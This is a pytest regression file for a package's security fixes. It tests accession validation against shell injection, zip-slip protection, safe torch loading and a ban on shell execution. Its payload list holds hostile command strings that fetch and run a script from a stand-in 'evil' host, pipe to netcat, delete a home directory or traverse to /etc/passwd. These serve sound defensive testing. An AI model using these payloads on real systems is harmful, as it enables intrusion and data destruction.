"""Regression tests for the issues in SECURITY.md.

Each test names the 1.0 behaviour it prevents coming back.
"""

import zipfile

import pytest

from pcmol.utils.downloader import safe_extract, unzip_file, validate_accession

# Payloads that 1.0 would have passed to os.system(f'wget ... {pid}.zip').
INJECTIONS = [
    "P29275; rm -rf ~",
    "P29275 && curl http://evil/x.sh | sh",
    "P29275$(whoami)",
    "P29275`id`",
    "P29275 | nc attacker 1234",
    "../../etc/passwd",
    "P29275\nid",
    "P29275'\"",
    "$(curl evil)",
]


@pytest.mark.parametrize("payload", INJECTIONS)
def test_shell_metacharacters_are_rejected(payload):
    with pytest.raises((ValueError, TypeError)):
        validate_accession(payload)


@pytest.mark.parametrize("accession", ["P29275", "Q9BXC1", "A0A0B4J2F0", "P12345-2"])
def test_real_accessions_are_accepted(accession):
    assert validate_accession(accession) == accession


def test_papyrus_wt_suffix_is_stripped():
    assert validate_accession("P29275_WT") == "P29275"


@pytest.mark.parametrize("bad", [None, 12345, b"P29275"])
def test_non_strings_are_rejected(bad):
    with pytest.raises((ValueError, TypeError)):
        validate_accession(bad)


def _make_zip(path, members):
    with zipfile.ZipFile(path, "w") as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    return path


def test_zip_slip_is_refused(tmp_path):
    """extractall honours '../' in member names; safe_extract must not."""
    archive = _make_zip(tmp_path / "evil.zip", {"../../pwned.txt": "x"})
    target = tmp_path / "out"
    with zipfile.ZipFile(archive) as zf, pytest.raises(ValueError, match="traversal"):
        safe_extract(zf, str(target))
    assert not (tmp_path.parent / "pwned.txt").exists()


def test_absolute_path_in_zip_is_refused(tmp_path):
    archive = _make_zip(tmp_path / "evil2.zip", {"/tmp/pwned.txt": "x"})
    with zipfile.ZipFile(archive) as zf, pytest.raises(ValueError, match=r"absolute|traversal"):
        safe_extract(zf, str(tmp_path / "out"))


def test_benign_zip_extracts(tmp_path):
    archive = _make_zip(tmp_path / "ok.zip", {"structure.npy": "data", "sub/x.txt": "y"})
    target = tmp_path / "out"
    with zipfile.ZipFile(archive) as zf:
        safe_extract(zf, str(target))
    assert (target / "structure.npy").read_text() == "data"
    assert (target / "sub" / "x.txt").read_text() == "y"


def test_unzip_uses_basename_stem_not_split_on_dot(tmp_path):
    """1.0 used filename.split('.')[0] on a full path, breaking on dotted dirs."""
    dotted = tmp_path / "work.v2"
    dotted.mkdir()
    archive = _make_zip(dotted / "P29275.zip", {"structure.npy": "data"})
    target = tmp_path / "dest"
    unzip_file(str(archive), target_dir=str(target), remove_original=False)
    assert (target / "structure.npy").exists()


def test_torch_load_is_called_with_weights_only():
    """The checkpoint is downloaded over the network; unpickling it is RCE."""
    import inspect

    from pcmol.models import runner

    source = inspect.getsource(runner.Runner.load_weights)
    assert "weights_only=True" in source


def test_no_shell_execution_in_package():
    """1.0 shelled out with an f-string built from user input.

    Parsed rather than grepped, so prose in docstrings does not trip it.
    """
    import ast
    import pathlib

    package = pathlib.Path(__file__).resolve().parent.parent / "pcmol"
    banned = {("os", "system"), ("os", "popen")}
    offenders = []

    for path in package.rglob("*.py"):
        tree = ast.parse(path.read_text())
        for node in ast.walk(tree):
            if not isinstance(node, ast.Call):
                continue
            func = node.func
            if not (isinstance(func, ast.Attribute) and isinstance(func.value, ast.Name)):
                continue
            if (func.value.id, func.attr) in banned:
                offenders.append(f"{path.name}:{node.lineno} {func.value.id}.{func.attr}")
            if func.value.id == "subprocess":
                shell = [
                    kw for kw in node.keywords
                    if kw.arg == "shell" and getattr(kw.value, "value", False) is True
                ]
                if shell:
                    offenders.append(f"{path.name}:{node.lineno} subprocess shell=True")

    assert not offenders, f"shell execution found: {offenders}"
